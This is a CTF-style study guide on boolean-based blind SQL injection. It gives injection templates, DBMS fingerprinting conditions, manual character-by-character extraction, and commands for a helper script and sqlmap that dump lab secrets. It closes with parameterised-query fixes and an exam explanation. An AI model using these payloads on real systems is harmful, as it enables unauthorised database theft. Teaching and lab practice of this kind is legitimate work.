# Boolean-based blind SQLi (only true / false comes back)

**Signs**: no data and no DB errors on the page, but **true and false conditions look different**:
a count ("3 files" vs "0 files"), a row appears or not, "found"/"not found", a different length
or status code. Hints "ask, then count the answers", "some lines appear, some don't".

**Idea**: you can only ask yes/no questions. So ask "is the 1st character of the secret > 'm'?"
and binary-search each character (~7 questions per character). Slow by hand → use the script once
the oracle works; do the first steps by hand so you **know** it works.

---

## Step 1 — build the yes/no switch (the oracle)

Pick the template that fits; **COND** is where your question goes.

| Shape | Template | TRUE looks like |
|---|---|---|
| search/count (base query matches nothing, OR adds your condition) | `zzz' OR (COND)-- -` | count > 0 / rows listed |
| keep the original row only when COND is true | `<normal value>' AND (COND)-- -` | the normal row shows |
| marker row via UNION (N columns, see [union-based](union-based.md) step 1) | `zzz' UNION SELECT 1,'MARKQ',3,4 WHERE (COND)--` | the word `MARKQ` appears |
| numeric id | `1 AND (COND)` | the normal item |

**Test it — this is the most important step:**

| Send with COND = | You must see | If not |
|---|---|---|
| `1=1` | the TRUE page | wrong quote/comment/context: back to [detection](detection.md) |
| `1=2` | the FALSE page | the condition isn't evaluated: try another template |

Write down **what exactly differs** (the text `1 file`, the marker, the length…): that's your
`--true-text` / `--true-regex` for the script.

## Step 2 — which DBMS? (one question each)

| COND | TRUE only on |
|---|---|
| `sqlite_version() IS NOT NULL` | SQLite |
| `@@version LIKE '%MariaDB%'` / `CONNECTION_ID()>0` | MariaDB / MySQL |
| `version() LIKE 'PostgreSQL%'` | PostgreSQL |
| `LEN('ab')=2` | MSSQL |

The DBMS fixes the function names in the next steps:

| | SQLite | MySQL/MariaDB | PostgreSQL | MSSQL |
|---|---|---|---|---|
| char code of position p | `unicode(substr(S,p,1))` | `ASCII(SUBSTRING(S,p,1))` | `ASCII(SUBSTRING(S,p,1))` | `ASCII(SUBSTRING(S,p,1))` |
| length | `length(S)` | `CHAR_LENGTH(S)` | `LENGTH(S)` | `LEN(S)` |
| list tables | `(SELECT group_concat(name) FROM sqlite_master WHERE type='table')` | `(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database())` | `(SELECT string_agg(table_name,',') FROM information_schema.tables WHERE table_schema='public')` | `(SELECT STRING_AGG(name,',') FROM sys.tables)` |
| list columns of T | `(SELECT sql FROM sqlite_master WHERE name='T')` | `(SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='T')` | `(SELECT string_agg(column_name,',') FROM information_schema.columns WHERE table_name='T')` | same as Postgres with `STRING_AGG` |

## Step 3 — read one string S by hand (to understand it)

Example: SQLite, S = the table list.
```
COND = length((SELECT group_concat(name) FROM sqlite_master WHERE type='table')) > 10     → TRUE
COND = length(...) > 20                                                                    → FALSE   ⇒ length is 11..20
...binary search the length...
COND = unicode(substr((SELECT group_concat(...)),1,1)) > 109      → TRUE  ('m' = 109)
COND = unicode(substr(...,1,1)) > 115                             → FALSE
COND = unicode(substr(...,1,1)) = 116                             → FALSE … = 115 → TRUE ⇒ 1st char 's'
```
Do this for 2–3 characters until it clicks, then let the script do the rest.

## Step 4 — walk the schema with the script (each output → next `--query`)

```bash
# a) tables  → you get e.g. "files,vault"            → pick T
python scripts/sqli/blind_bool.py "$T/search?q={}" --template "zzz' OR ({cond})-- " \
  --true-regex '[1-9][0-9]* file' --dbms sqlite \
  --query "SELECT group_concat(name) FROM sqlite_master WHERE type='table'"
# b) columns of T → "CREATE TABLE vault (id INTEGER, secret TEXT)"   → pick C
  ... --query "SELECT sql FROM sqlite_master WHERE name='vault'"
# c) the data → flag{…}
  ... --query "SELECT secret FROM vault LIMIT 1"
```
MySQL/MariaDB a) and b): `--dbms mysql --query "SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()"`,
then `"SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='vault'"`.

Options: `{}` in the URL is the injection point (the script URL-encodes it) · `--post 'q={}'` for
forms · `--json '{"q":"{}"}'` for JSON/GraphQL · `-c 'session=…'` cookie ·
`--true-text MARKQ` / `--true-regex …` / `--false-text 'No results'` / `--true-status 200`.

The script first checks `1=1` → TRUE and `1=2` → FALSE and stops with
`[!] oracle not working` if not — fix the template or the true-marker, not the query.

**Gotchas**: the page HTML-escapes your marker (`'` → `&#39;`) → use a plain alphanumeric marker
(`MARKQ`). Results look shifted/garbage → the TRUE marker also appears on FALSE pages; pick a more
specific one. Case matters: SQLite `=` is case-sensitive, MySQL's default collation is NOT — the
script compares char **codes**, so it's safe.

sqlmap: `sqlmap -u "$T/search?q=x" --technique=B --string '1 file' --dbms sqlite --dump`

Seen in: `sqli4` (DropLite: match count, content of `quarterly-keys.txt`), `sqli5` (Daily Byte: marker
row via UNION, `vault.secret`; page HTML-escapes the marker — use a plain-alnum marker).

## Why it happens
The program builds the SQL **text** by gluing user input into it, so the database parses
part of the input as SQL code. The quote/number you send ends the "data" part early and the rest
is executed. Nothing is printed, but **the result changes something visible** (a count, a row, a
message). That one bit of difference lets you ask the database yes/no questions.
```python
n = db.execute(f"SELECT COUNT(*) FROM files WHERE name LIKE '%{q}%'").fetchone()[0]
return f"{n} files"                         # q = "zzz' OR (substr((SELECT secret FROM vault),1,1)='f')-- "
```

## Fix
```python
cur.execute(f"SELECT * FROM t WHERE x = '{v}'")          # vulnerable: v becomes code
cur.execute("SELECT * FROM t WHERE x = ?", (v,))         # fixed: v is always just a value
```
```php
$pdo->query("SELECT * FROM t WHERE x = '" . $_GET['v'] . "'");                 // vulnerable
$st = $pdo->prepare("SELECT * FROM t WHERE x = ?"); $st->execute([$_GET['v']]); // fixed
```
- Hiding output does **not** fix SQLi — only parameters do.

**Explain it (exam)**: "Boolean-based blind SQL injection (CWE-89): the result count differs for true
and false conditions, so each request leaks one bit; binary search on `unicode(substr(secret,p,1))`
extracts the secret character by character. Fix: parameterised queries."
